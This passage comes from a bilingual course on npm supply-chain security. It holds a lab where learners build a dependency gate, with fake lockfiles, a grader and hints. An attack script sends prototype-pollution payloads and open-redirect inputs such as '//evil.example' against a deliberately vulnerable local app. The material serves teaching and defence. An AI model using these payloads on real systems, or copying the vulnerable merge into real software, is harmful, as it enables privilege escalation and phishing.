<div class="kv"><span class="k">npm provenance (Chứng thực xuất xứ npm)</span><span class="v">Chữ ký mật mã (qua Sigstore) chứng minh gói trên npm được đóng gói trực tiếp từ một commit công khai cụ thể trên hệ thống CI.</span></div>
<div class="kv"><span class="k">Protestware (Mã phản kháng)</span><span class="v">Mã phá hoại do chính tác giả hợp pháp cố ý đưa vào gói để phản đối (ví dụ vụ <code>colors</code> và <code>faker</code> tháng 1/2022).</span></div>
<div class="kv"><span class="k">Vendoring (Chép mã nội bộ)</span><span class="v">Chép thẳng một đoạn mã tiện ích nhỏ đã kiểm định vào repo của bạn (giữ nguyên giấy phép gốc) để không bị ảnh hưởng khi gói ngoài đổi chủ.</span></div>
<div class="kv"><span class="k">Phantom dependency (Phụ thuộc bóng ma)</span><span class="v">Gói được code <code>import</code> trực tiếp dù không khai báo trong <code>package.json</code>, chỉ chạy ăn may nhờ cấu trúc phẳng của <code>node_modules</code>.</span></div>
<div class="kv"><span class="k">Copyleft licence (Giấy phép GPL / AGPL)</span><span class="v">Nhóm giấy phép mã nguồn mở ràng buộc sản phẩm phái sinh hoặc chạy dịch vụ mạng phải mở mã nguồn theo điều khoản tương thích — thường bị hạn chế trong dự án công ty.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Mỗi lệnh <code>npm install</code> là một bản hợp đồng tin cậy dài hạn với hàng chục phụ thuộc bắc cầu và người bảo trì, không phải món đồ miễn phí — cắt giảm phụ thuộc là tuyến phòng thủ gốc mạnh nhất trước <strong>A03:2025 Software Supply Chain Failures</strong>.</li>
<li>Các sự cố thật (<code>left-pad</code> 2016, <code>colors</code>/<code>faker</code> 2022, <code>polyfill.io</code> 2024, <code>xz-utils</code> <code>CVE-2024-3094</code> 2024) chứng minh gói tí hon, tên miền cũ và maintainer đơn độc đều có thể đánh sập build hoặc mang cửa hậu.</li>
<li>Luôn soi 7 tiêu chí trước khi thêm gói mới: tính cần thiết, số phụ thuộc bắc cầu, nhịp bảo trì &amp; bus factor, lifecycle scripts &amp; npm provenance, lịch sử vá CVE, độ khớp tên/kho GitHub và giấy phép.</li>
<li>Ưu tiên API có sẵn của Node.js (<code>fetch</code>, <code>new URL()</code>, <code>node:crypto</code>, <code>Intl</code>, <code>structuredClone</code>, <code>node:test</code>) và tự viết các hàm tiện ích nhỏ 5–30 dòng — nhưng <strong>tuyệt đối không</strong> tự viết thuật toán mật mã, bộ lọc HTML hay bộ phân tích định dạng phức tạp.</li>
<li>Chỉ xoá dòng <code>import</code> hay chuyển vào <code>devDependencies</code> không làm biến mất rủi ro chuỗi cung ứng; luôn chạy <code>npm uninstall</code> (hoặc <code>mvn dependency:analyze</code> và <code>&lt;exclusions&gt;</code> bên Spring Boot) và giữ lockfile gọn sạch.</li>
<li>Đọc thêm khoá liên quan: <a href="/courses/nodejs">Node.js</a>, <a href="/courses/spring-boot">Spring Boot</a>, <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a> và <a href="/courses/software-architecture">Software Architecture</a>.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A03 Software Supply Chain Failures</span><span class="lc-sub">Tài liệu chính thức OWASP Top 10:2025 về lỗi chuỗi cung ứng phần mềm và vai trò của việc thu gọn phụ thuộc.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Bảng hướng dẫn thực chiến về thẩm định thư viện bên thứ ba, cắt tỉa gói thừa và kiểm chứng nguồn gốc.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/crypto.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Node.js — node:crypto</span><span class="lc-sub">Tra cứu các hàm mật mã tích hợp sẵn 0 phụ thuộc: randomUUID(), timingSafeEqual() và scryptSync().</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/permissions.html" target="_blank" rel="noopener">
  <span class="lc-ico">🚧</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — Permissions</span><span class="lc-sub">Permission Model chặn được gì, và giới hạn của nó trước mã độc hại.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/url.html" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Node.js — WHATWG URL API</span><span class="lc-sub">Bộ phân tích URL chuẩn trình duyệt có sẵn trong Node.js để kiểm tra origin và chặn Open Redirect mà không cần gói ngoài.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/trusted-publishers" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">Tài liệu npm — Trusted Publishers &amp; Provenance</span><span class="lc-sub">Cơ chế xác thực bằng chữ ký mật mã chứng minh gói npm được build thẳng từ pipeline CI chính thức.</span></span>
</a>
<a class="link-card" href="https://maven.apache.org/plugins/maven-dependency-plugin/analyze-mojo.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Apache Maven Dependency Plugin — dependency:analyze</span><span class="lc-sub">Hướng dẫn chính thức của Maven để phát hiện file JAR khai báo thừa và phụ thuộc bắc cầu dùng ké trong Spring Boot.</span></span>
</a>
</div>
`,
    },
    {
      title: "8.5 — 🧪 Lab 8: build a supply chain gate + 🛠 Project Milestone 8|||8.5 — 🧪 Lab 8: dựng cổng gác chuỗi cung ứng + 🛠 Mốc dự án 8",
      slug: "sec-8-5-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Tự viết cổng gác vá phụ thuộc bắc cầu, phân loại cảnh báo, soi lockfile và CI, kiểm kê thành phần, thay gói bỏ hoang, rồi áp vào dự án của bạn.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 8 · Lab 8.5 · Supply chain and dependencies</span>
<h2>Build a gate that stops a risky dependency before it reaches your server</h2>
<p class="lead">The last four lessons gave you the pieces: read advisories, block malicious packages, automate updates, depend on less. This lab joins them into a <strong>gate</strong> program (pass or block) that you write yourself, with a grader, and then apply to your own project.</p>

<h3>1. Context and task</h3>
<p>Friday evening, your team is about to deploy a lab room booking site. The team lead writes: "npm audit is red, shall I run <code>npm audit fix --force</code> to turn it green and ship?". The project currently has:</p>
<ul>
<li>A <strong>transitive dependency</strong> (pulled in by another package) with a <strong>prototype pollution</strong> flaw (outside data can change the shared template of every object).</li>
<li>A package whose name looks very much like <code>express</code> and nobody remembers adding. This is <strong>typosquatting</strong> (publishing a look-alike name to catch typos).</li>
<li>A <strong>workflow</strong> (the file describing what CI runs) that uses a stranger's action at branch <code>@main</code>.</li>
<li>A tiny redirect-checking package that is abandoned and checks badly.</li>
</ul>
<p><strong>Analogy:</strong> you guard the kitchen door of a restaurant. Before ingredients go in, you check: is the supplier's name right, is the seal intact, does anyone demand to walk into the kitchen, which batches are recalled, and what is in the storeroom.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Patch the right place (Lesson 8.1)</div><div class="lz-nsub">Update in range first; if the parent blocks the fix, force it with overrides. Rank advisories by real risk.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Inspect the lockfile (Lesson 8.2)</div><div class="lz-nsub">Unknown install scripts, odd sources, missing hashes, look-alike names.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Inspect CI and take inventory (Lesson 8.3)</div><div class="lz-nsub">Actions pinned by SHA, least privilege, a component list.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Drop what you do not need (Lesson 8.4)</div><div class="lz-nsub">Replace an abandoned package with a built-in API, and test the bypasses.</div></div></div>
</div>
<div class="callout danger"><p><strong>Ethics rule:</strong> every attack in this lab runs only against a test server you start yourself on <code>127.0.0.1</code>. Never send a payload (attack data) to somebody else's site, never publish a look-alike package to npm. Doing so without permission breaks the law.</p></div>
<p><strong>What have real attackers done?</strong></p>
<ul>
<li><strong>Equifax 2017</strong> (CVE-2017-5638, Apache Struts): a fix existed from March 2017 but one web portal was not patched; data of about 147 million people was exposed. Defence: keep an inventory and patch by priority.</li>
<li><strong>event-stream 2018</strong> (npm): a new maintainer added a dependency carrying Bitcoin-wallet-stealing code. Defence: read the lockfile changes in every PR (pull request).</li>
<li><strong>tj-actions/changed-files, March 2025</strong> (CVE-2025-30066): tags were moved to a malicious commit and secrets could be printed to CI logs. Defence: pin actions by commit SHA.</li>
</ul>

<h3>2. Setup</h3>
<p>You need Node 22 or newer, no package installs, no network. Make an empty folder and copy the files from sections 3 and 5 into it (the file in section 7 can wait, see the table). <strong>All packages, versions and advisories in this lab are fake data</strong> (<code>LAB-ADV-*</code> ids are not real CVEs; the name <code>sharp</code> is only borrowed to have one package allowed to run a script). Nothing real is downloaded or installed.</p>
<table><thead><tr><th>File</th><th>Role</th><th>Do you edit it?</th></tr></thead><tbody>
<tr><td><code>fixtures.mjs</code></td><td>Fake lockfile, fake advisories, policy, workflow</td><td>No</td></tr>
<tr><td><code>app.mjs</code></td><td>Test web app on 127.0.0.1</td><td>No</td></tr>
<tr><td><code>gate-starter.mjs</code></td><td>Starter code</td><td><strong>Yes</strong> — copy it to <code>gate.mjs</code> and edit</td></tr>
<tr><td><code>01-attack.mjs</code></td><td>Shows the holes with your own eyes</td><td>No</td></tr>
<tr><td><code>02-grade.mjs</code></td><td>Grader</td><td>No</td></tr>
<tr><td><code>03-half-fix.mjs</code></td><td>Section 7: shows fixes that are not enough. It imports <code>gate-solution.mjs</code></td><td>No — run it only after copying the solution at the end</td></tr>
</tbody></table>

<h3>3. Starter code (it runs, but it is naive)</h3>
<p>The <strong>lockfile</strong> (<code>package-lock.json</code>) records exactly which packages were installed. In <code>fixtures.mjs</code> each <code>node_modules/…</code> key is one package; <code>dev: true</code> means development only; <code>hasInstallScript</code> means the package wants to run code during install; <code>integrity</code> is a hash that detects a swapped file.</p>
<p>Syntax to know: <code>...extra</code> (spread) copies every property of <code>extra</code> into the new object. For example <code>{ a: 1, ...{ b: 2 } }</code> gives <code>{ a: 1, b: 2 }</code>.</p>
<p><code>fixtures.mjs</code></p>
<pre><code class="language-javascript">// Fake data only: nothing is downloaded or installed.
const REG = 'https://registry.npmjs.org/';
const pkg = (name, version, extra = {}) =&gt; ({
  version, resolved: REG + name + '/-/' + version + '.tgz', integrity: 'sha512-DEMO', ...extra,
});

export const lock = {
  lockfileVersion: 3,
  packages: {
    '': {
      dependencies: { 'mini-config-loader': '^3.0.0', 'tiny-redirect-guard': '0.1.0', sharp: '0.33.0', expresss: '^1.0.0' },
      devDependencies: { 'mini-lint': '^2.0.0' },
    },
    // Exact pin (no ^): an in-range update can never reach the fixed 1.2.1.
    'node_modules/mini-config-loader': pkg('mini-config-loader', '3.0.0', { dependencies: { 'mini-merge': '1.2.0' } }),
    'node_modules/mini-merge': pkg('mini-merge', '1.2.0'),
    'node_modules/tiny-redirect-guard': pkg('tiny-redirect-guard', '0.1.0'),
    'node_modules/sharp': pkg('sharp', '0.33.0', { hasInstallScript: true }),
    'node_modules/expresss': { version: '1.0.0', resolved: 'http://files.lab.invalid/expresss.tgz', hasInstallScript: true },
    'node_modules/mini-lint': pkg('mini-lint', '2.0.0', { dev: true, dependencies: { 'mini-glob': '^1.0.0', '@lab/colors': '1.0.0' } }),
    'node_modules/mini-glob': pkg('mini-glob', '1.0.0', { dev: true }),
    'node_modules/mini-lint/node_modules/@lab/colors': pkg('@lab/colors', '1.0.0', { dev: true }),
  },
};

// Made-up advisories (LAB-ADV-*), not real CVE or GHSA records.
export const advisories = [
  { id: 'LAB-ADV-1', name: 'mini-merge', severity: 'critical', fixed: '1.2.1' },
  { id: 'LAB-ADV-2', name: 'mini-glob', severity: 'high', fixed: '1.0.1' },
  { id: 'LAB-ADV-3', name: 'mini-config-loader', severity: 'high', fixed: '3.0.1' },
];

// What you learned by reading the code: does untrusted input reach the bad function?
export const reachable = { 'mini-merge': true, 'mini-glob': false, 'mini-config-loader': false };

export const policy = { allowedScripts: ['sharp@0.33.0'], popular: ['express', 'sharp', 'react', 'lodash'] };

export const workflow = &#96;name: ci
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: some-vendor/changed-files@main
      - run: npm install
      - run: npm test
&#96;;</code></pre>
<p>The test app has three routes: save display preferences, read admin statistics, and log in then redirect to <code>?next=</code>. The <code>registry</code> variable simulates "installing": your <code>overrides</code> decide which <code>mini-merge</code> copy the app gets. This is a simulation, not real npm.</p>
<p><code>app.mjs</code></p>
<pre><code class="language-javascript">import http from 'node:http';

// Two "published versions" of the transitive package, plus a breaking major.
function mergeOld(target, source) {
  for (const key of Object.keys(source)) {
    if (source[key] &amp;&amp; typeof source[key] === 'object') {
      if (!target[key]) target[key] = {};
      mergeOld(target[key], source[key]);
    } else target[key] = source[key];
  }
  return target;
}
const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);
function mergeFixed(target, source) {
  for (const key of Object.keys(source)) {
    if (BLOCKED.has(key)) continue;
    if (source[key] &amp;&amp; typeof source[key] === 'object') {
      if (!Object.hasOwn(target, key)) target[key] = {};
      mergeFixed(target[key], source[key]);
    } else target[key] = source[key];
  }
  return target;
}
const registry = {
  '1.2.0': { merge: mergeOld },
  '1.2.1': { merge: mergeFixed },
  '2.0.0': { deepMerge: mergeFixed }, // renamed export: breaking change
};

// Simulates "install": your override decides which copy the app gets.
export function startApp(impl, port) {
  const version = impl.overrides['mini-merge'] ?? '1.2.0';
  const lib = registry[version];
  const origin = 'http://127.0.0.1:' + port;
  const server = http.createServer(async (req, res) =&gt; {
    const send = (status, body, headers = {}) =&gt; { res.writeHead(status, headers); res.end(body); };
    try {
      const url = new URL(req.url, origin);
      if (url.pathname === '/api/preferences') {
        let raw = '';
        for await (const chunk of req) raw += chunk;
        return send(200, JSON.stringify(lib.merge({ theme: 'light' }, JSON.parse(raw))));
      }
      if (url.pathname === '/api/admin/stats') {
        const user = { name: 'student' };
        return user.isAdmin ? send(200, 'SECRET-STATS') : send(403, 'FORBIDDEN');
      }
      if (url.pathname === '/login') {
        const target = impl.safeNext(url.searchParams.get('next') ?? '/', origin);
        return target ? send(302, '', { Location: target }) : send(400, 'BAD_NEXT');
      }
      send(404, 'NOT_FOUND');
    } catch (err) { send(500, err.constructor.name); }
  });
  const call = async (path, body) =&gt; {
    const r = await fetch(origin + path, { method: body ? 'POST' : 'GET', body, redirect: 'manual' });
    return { status: r.status, body: await r.text(), location: r.headers.get('location') };
  };
  const close = () =&gt; { delete Object.prototype.isAdmin; server.closeAllConnections(); server.close(); };
  return new Promise((ok) =&gt; server.listen(port, '127.0.0.1', () =&gt; ok({ call, close, origin })));
}</code></pre>
<p>Two bits of syntax above: <code>a ?? b</code> takes <code>b</code> when <code>a</code> is <code>null</code>/<code>undefined</code>; <code>for await (const chunk of req)</code> reads the request body piece by piece until the end.</p>
<p><code>gate-starter.mjs</code></p>
<pre><code class="language-javascript">// Starter: it runs, but every part is naive. Fix all six exports.
export const overrides = {}; // like "overrides" in package.json

export function triage(advisories, lock, reachable) {
  return advisories.map((a) =&gt; ({ id: a.id, path: [a.name], action: 'fix-now' }));
}

export function scanLock(lock, policy) {
  return []; // "npm audit is clean, so we are fine"
}

export function checkWorkflow(text) {
  return text.includes('@main') ? ['UNPINNED:@main'] : [];
}

export function listComponents(lock) {
  return Object.keys(lock.packages[''].dependencies); // direct only
}

export function safeNext(next, origin) {
  return next.startsWith('/') ? next : null;
}</code></pre>
<p><code>01-attack.mjs</code></p>
<pre><code class="language-javascript">import { resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { startApp } from './app.mjs';
import { lock, policy } from './fixtures.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
const app = await startApp(impl, 18555); // 127.0.0.1 only: your own app
const show = (label, r) =&gt; console.log(label.padEnd(34), r.status, r.location ?? r.body);
try {
  show('GET  /api/admin/stats (before)', await app.call('/api/admin/stats'));
  show('POST /api/preferences (payload)', await app.call('/api/preferences', '{"__proto__":{"isAdmin":true}}'));
  show('GET  /api/admin/stats (after)', await app.call('/api/admin/stats'));
  show('GET  /login?next=//evil.example', await app.call('/login?next=%2F%2Fevil.example'));
  console.log('lock scan findings:', impl.scanLock(lock, policy).length);
} finally { app.close(); }</code></pre>
<p>Run: <code>node 01-attack.mjs ./gate-starter.mjs</code></p>
<div class="out">GET  /api/admin/stats (before)     403 FORBIDDEN
POST /api/preferences (payload)    200 {"theme":"light"}
GET  /api/admin/stats (after)      200 SECRET-STATS
GET  /login?next=//evil.example    302 //evil.example
lock scan findings: 0</div>
<p>Read the result: an ordinary student gets 403, sends one preference request, and <strong>becomes admin</strong>. The login route happily sends users to <code>//evil.example</code> (a browser reads that as another site — a base for phishing). And the lockfile scan reports 0 problems although a look-alike package sits in it.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Send JSON with __proto__</span><span class="lz-d">It looks like a normal save-preferences request.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">The transitive package merges recursively</span><span class="lz-d">It follows __proto__ to the shared Object.prototype.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Every object inherits isAdmin</span><span class="lz-d">Including the user object created by a later request.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">The admin door opens</span><span class="lz-d">Your route code has no mistake, yet it is breached.</span></div>
</div>

<h3>4. Numbered requirements</h3>
<ol>
<li><strong>overrides</strong> (forces a version of a transitive dependency): in this lab <code>mini-config-loader</code> pins <code>mini-merge</code> at exactly <code>1.2.0</code>, so make both payload styles (<code>__proto__</code> and <code>constructor.prototype</code>) harmless while the normal request <code>{"theme":"dark"}</code> still answers correctly.</li>
<li><strong>triage</strong> (rank advisories): return an array of <code>{ id, path, action }</code>. Rules: a <code>dev</code> package ⇒ <code>schedule</code>; a production package, severity <code>high</code>/<code>critical</code>, reachable from your code ⇒ <code>fix-now</code>; otherwise <code>fix-soon</code>. <strong>If reachability is unknown, treat it as reachable.</strong> <code>path</code> is the chain of packages from the project to the flawed one.</li>
<li><strong>scanLock</strong>: return a sorted array of <code>RULE:package</code> strings. <code>SCRIPT</code>: has an install script and <code>name@version</code> is not approved. <code>SOURCE</code>: not downloaded from <code>https://registry.npmjs.org/</code>. <code>NO_INTEGRITY</code>: no hash. <code>LOOKALIKE</code>: name differs by exactly one letter from a popular name in the policy.</li>
<li><strong>checkWorkflow</strong>: <code>UNPINNED:…</code> (action not pinned to a 40-character SHA; local actions starting with <code>./</code> are exempt), <code>NPM_INSTALL</code> (CI must use <code>npm ci</code>), <code>SCRIPTS_ON</code> (<code>npm ci</code> without <code>--ignore-scripts</code>), <code>NO_PERMISSIONS</code> (no top-level <code>permissions:</code>).</li>
<li><strong>listComponents</strong>: list every component, including transitive, dev and nested ones, as a <strong>purl</strong> (package URL), for example <code>pkg:npm/%40lab/colors@1.0.0</code>. This is the core of an <strong>SBOM</strong> (software bill of materials).</li>
<li><strong>safeNext</strong>: drop the tiny package and write it with <code>new URL()</code>. Return only a path on your own site, otherwise <code>null</code>.</li>
<li>Write <code>docs/supply-chain.md</code> (half a page): why not <code>--force</code>, what the look-alike package could have done, and which secrets you must rotate if its script ever ran.</li>
</ol>
<div class="callout ok"><p><strong>Not every transitive flaw needs <code>overrides</code>. Try an in-range update first.</strong> Look at the range the parent declares (<code>npm explain mini-merge</code> shows it):</p>
<ul>
<li>Parent declares <code>^1.2.0</code> (any 1.x from 1.2.0 up): 1.2.1 is already allowed. <code>npm update mini-merge</code> or <code>npm audit fix</code> (without <code>--force</code>) is enough.</li>
<li>Parent declares <code>1.2.0</code> (exact pin): 1.2.1 is outside the range. First see whether a newer parent release accepts the fix; if none does, use <code>overrides</code> and test.</li>
</ul>
<p>The lab uses the exact pin to simulate the second situation.</p></div>
<div class="callout warn"><p><strong>What if the fake package really was installed?</strong> Removing it is not enough. Its install script may already have read environment variables and config files. Treat the secrets on that machine as leaked: revoke, reissue, check logs, tell your lead.</p></div>

<h3>5. The grader</h3>
<p><code>assert.equal</code> / <code>assert.deepEqual</code> are assertions: if wrong they throw and the case becomes FAIL. <code>structuredClone</code> makes a deep copy so a case can modify it without touching the original.</p>
<p><code>02-grade.mjs</code></p>
<pre><code class="language-javascript">import assert from 'node:assert/strict';
import { resolve } from 'node:path';
import { pathToFileURL } from 'node:url';
import { startApp } from './app.mjs';
import { advisories, lock, policy, reachable, workflow } from './fixtures.mjs';

const impl = await import(pathToFileURL(resolve(process.argv[2])));
let score = 0;
async function check(name, points, fn) {
  try { await fn(); score += points; console.log('PASS', name, '+' + points); }
  catch (err) { console.log('FAIL', name, '-', err.message.split('&#92;n')[0]); }
}

await check('C1 attack blocked, feature still works', 2, async () =&gt; {
  const app = await startApp(impl, 18556);
  try {
    for (const body of ['{"__proto__":{"isAdmin":true}}', '{"constructor":{"prototype":{"isAdmin":true}}}']) {
      await app.call('/api/preferences', body);
      assert.equal((await app.call('/api/admin/stats')).status, 403, 'student became admin');
    }
    const ok = await app.call('/api/preferences', '{"theme":"dark"}');
    assert.equal(ok.body, '{"theme":"dark"}', 'normal request broke: ' + ok.status + ' ' + ok.body);
  } finally { app.close(); }
});
await check('C2 triage: action and dependency path', 2, () =&gt; {
  const rows = impl.triage(advisories, lock, reachable);
  assert.deepEqual(rows.map((r) =&gt; r.action), ['fix-now', 'schedule', 'fix-soon'], 'wrong priority');
  assert.deepEqual(rows[0].path, ['mini-config-loader', 'mini-merge'], 'wrong path');
  assert.equal(impl.triage(advisories, lock, {})[0].action, 'fix-now', 'unknown treated as safe');
});
await check('C3 lockfile scan finds the planted package', 1.5, () =&gt; {
  assert.deepEqual(impl.scanLock(lock, policy),
    ['LOOKALIKE:expresss', 'NO_INTEGRITY:expresss', 'SCRIPT:expresss', 'SOURCE:expresss'], 'findings differ');
  const bumped = structuredClone(lock);
  bumped.packages['node_modules/sharp'].version = '0.33.1';
  assert.ok(impl.scanLock(bumped, policy).includes('SCRIPT:sharp'), 'new version kept old approval');
});
await check('C4 workflow weaknesses', 1, () =&gt; {
  assert.deepEqual(impl.checkWorkflow(workflow), ['NO_PERMISSIONS', 'NPM_INSTALL',
    'UNPINNED:actions/checkout@v4', 'UNPINNED:some-vendor/changed-files@main'], 'findings differ');
  assert.deepEqual(impl.checkWorkflow('permissions:&#92;n  contents: read&#92;nsteps:&#92;n  - run: npm ci&#92;n'), ['SCRIPTS_ON']);
});
await check('C5 component list is complete', 1, () =&gt; {
  const list = impl.listComponents(lock);
  assert.equal(list.length, 8, 'expected 8 components, got ' + list.length);
  assert.ok(list.includes('pkg:npm/%40lab/colors@1.0.0'), 'nested scoped package missing');
});
await check('C6 redirect stays on our site', 1, () =&gt; {
  const origin = 'http://127.0.0.1:18556';
  for (const bad of ['//evil.example', '/&#92;&#92;evil.example', '/..//evil.example', 'https://evil.example', 'javascript:alert(1)'])
    assert.equal(impl.safeNext(bad, origin), null, 'accepted ' + bad);
  assert.equal(impl.safeNext('/dashboard?tab=1', origin), '/dashboard?tab=1', 'good path refused');
});
await check('C7 a clean project raises nothing', 0.5, () =&gt; {
  const clean = structuredClone(lock);
  delete clean.packages['node_modules/expresss'];
  assert.deepEqual(impl.scanLock(clean, policy), [], 'false positive in lock scan');
  const good = 'permissions:&#92;n  contents: read&#92;nsteps:&#92;n  - uses: actions/checkout@' + 'a'.repeat(40) +
    ' # v4&#92;n  - run: npm ci --ignore-scripts&#92;n';
  assert.deepEqual(impl.checkWorkflow(good), [], 'false positive in workflow');
});
console.log('SCORE', score + '/9 (+1 point for your written report)');
process.exitCode = score === 9 ? 0 : 1;</code></pre>
<p>On the starter code: <code>node 02-grade.mjs ./gate-starter.mjs</code></p>
<div class="out">FAIL C1 attack blocked, feature still works - student became admin
FAIL C2 triage: action and dependency path - wrong priority
FAIL C3 lockfile scan finds the planted package - findings differ
FAIL C4 workflow weaknesses - findings differ
FAIL C5 component list is complete - expected 8 components, got 4
FAIL C6 redirect stays on our site - accepted //evil.example
PASS C7 a clean project raises nothing +0.5
SCORE 0.5/9 (+1 point for your written report)</div>
<p>C7 passes from the start because an empty scanner never raises a false alarm. It is also a reminder: <strong>"no warnings" does not mean safe</strong>.</p>

<h3>6. Three levels of hints (open one level at a time)</h3>
<h4>Level 1 — direction</h4>
<ul>
<li>Which package has the flaw, and which one pulls it in? You cannot edit their code, but you can choose the version. Check the range the parent declares: does it already allow the fix?</li>
<li><code>scanLock</code> and <code>listComponents</code> need the same thing: a flat list of every entry in <code>lock.packages</code> except the empty key <code>''</code> (the project itself).</li>
<li>For the redirect, check <em>the string you are about to send</em>, not only the one you received.</li>
</ul>
<h4>Level 2 — tools</h4>
<ul>
<li>Package name: <code>path.split('node_modules/').at(-1)</code>.</li>
<li>Dependency path: breadth-first search (BFS: all near nodes before far ones), each queue item being a whole chain of names.</li>
<li>40-character SHA: the pattern <code>/@[0-9a-f]{40}$/</code>. Strip <code># …</code> comments before matching.</li>
<li>One letter apart: find the first differing position, skip one character in the longer string (or in both if equal length), the tails must match.</li>
</ul>
<h4>Level 3 — nearly the solution</h4>
<ul>
<li><code>overrides = { 'mini-merge': '1.2.1' }</code>. Version 2.0.0 renamed the exported function.</li>
<li><code>action</code>: default <code>fix-soon</code>; dev gives <code>schedule</code>; serious and <code>reachable[name] !== false</code> gives <code>fix-now</code>.</li>
<li><code>safeNext</code>: require a leading <code>/</code>, build <code>new URL(next, origin)</code>, compare <code>url.origin</code>, then reject <code>url.pathname.startsWith('//')</code>.</li>
</ul>

<h3>7. Traps and fixes that are NOT enough</h3>
<div class="callout warn"><p><strong>Read only for now.</strong> <code>03-half-fix.mjs</code> imports <code>./gate-solution.mjs</code>. Run it only after you have copied <code>gate-solution.mjs</code> from the ✅ section; without it Node stops with a module-not-found error. For now, just read the output below.</p></div>
<p><code>03-half-fix.mjs</code></p>
<pre><code class="language-javascript">import { startApp } from './app.mjs';
import { advisories, lock, policy } from './fixtures.mjs';
import { safeNext, scanLock } from './gate-solution.mjs';

console.log('1) override to a breaking major');
let app = await startApp({ overrides: { 'mini-merge': '2.0.0' }, safeNext }, 18557);
const r = await app.call('/api/preferences', '{"theme":"dark"}');
console.log('   normal request -&gt;', r.status, r.body);
app.close();

console.log('2) block only the string "__proto__" in the body');
app = await startApp({ overrides: {}, safeNext }, 18558);
const filter = (body) =&gt; body.includes('__proto__');
for (const body of ['{"__proto__":{"isAdmin":true}}', '{"constructor":{"prototype":{"isAdmin":true}}}']) {
  delete Object.prototype.isAdmin;
  if (!filter(body)) await app.call('/api/preferences', body);
  console.log('   blocked by filter:', filter(body), '| admin stats -&gt;', (await app.call('/api/admin/stats')).status);
}
app.close();

console.log('3) trust the advisory list only');
console.log('   advisories about expresss:', advisories.filter((a) =&gt; a.name === 'expresss').length);
console.log('   our lock scan about expresss:', scanLock(lock, policy).filter((f) =&gt; f.endsWith(':expresss')).length);</code></pre>
<div class="out">1) override to a breaking major
   normal request -&gt; 500 TypeError
2) block only the string "__proto__" in the body
   blocked by filter: true | admin stats -&gt; 403
   blocked by filter: false | admin stats -&gt; 200
3) trust the advisory list only
   advisories about expresss: 0
   our lock scan about expresss: 4</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "run --force until the red is gone".</strong> <code>--force</code> lets npm go outside the ranges you declared, often by raising a <em>direct</em> dependency to a new major with breaking changes. Case 1 only illustrates the consequence of landing on a breaking major (the hole is gone but saving preferences returns 500); it does not reproduce which versions <code>--force</code> would pick, and it does not mean <code>--force</code> would move <code>mini-merge</code> to 2.0.0 when 1.2.1 fixes the flaw. Instead: read the advisory, pick the smallest fixed version, run tests, then deploy.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — filtering dangerous strings in the body.</strong> Case 2: <code>__proto__</code> is blocked, but the <code>constructor.prototype</code> route gets through and the student still becomes admin. Fix the merge itself (the patched version) instead of chasing strings.</p></div>
<table><thead><tr><th>NOT enough</th><th>Right</th></tr></thead><tbody>
<tr><td>"npm audit is clean so nothing is malicious"</td><td>Audit only knows published advisories; also check scripts, sources, names, lockfile diff</td></tr>
<tr><td>Moving a suspicious package to devDependencies</td><td>Remove it; developer machines and CI runners hold secrets too</td></tr>
<tr><td>Approving a script by package name, forever</td><td>Approve <code>name@version</code>; a new version is reviewed again</td></tr>
<tr><td>Pinning an action with <code>@v4</code></td><td>Pin the full SHA and let a bot open upgrade PRs</td></tr>
<tr><td>An SBOM with direct dependencies only</td><td>Include transitive and nested copies</td></tr>
</tbody></table>

<h3>8. Detection outside the lab: real commands for your project</h3>
<p>These read a real Node project or call the registry, so they are <strong>not run in this lesson</strong>. Run them inside your own project:</p>
<pre><code class="language-bash"><span class="tok-comment"># Which advisories hit production dependencies? Read: package, severity, is a fix available.</span>
npm audit --omit=dev

<span class="tok-comment"># Who pulls this package in? Read the chain upward to your package.json, with the range each parent declares.</span>
npm explain package-name

<span class="tok-comment"># Do registry signatures and provenance verify? Any "invalid" or "missing" needs investigating.</span>
npm audit signatures

<span class="tok-comment"># What is inside this build? Writes the component inventory to sbom.json.</span>
npm sbom --sbom-format cyclonedx &gt; sbom.json

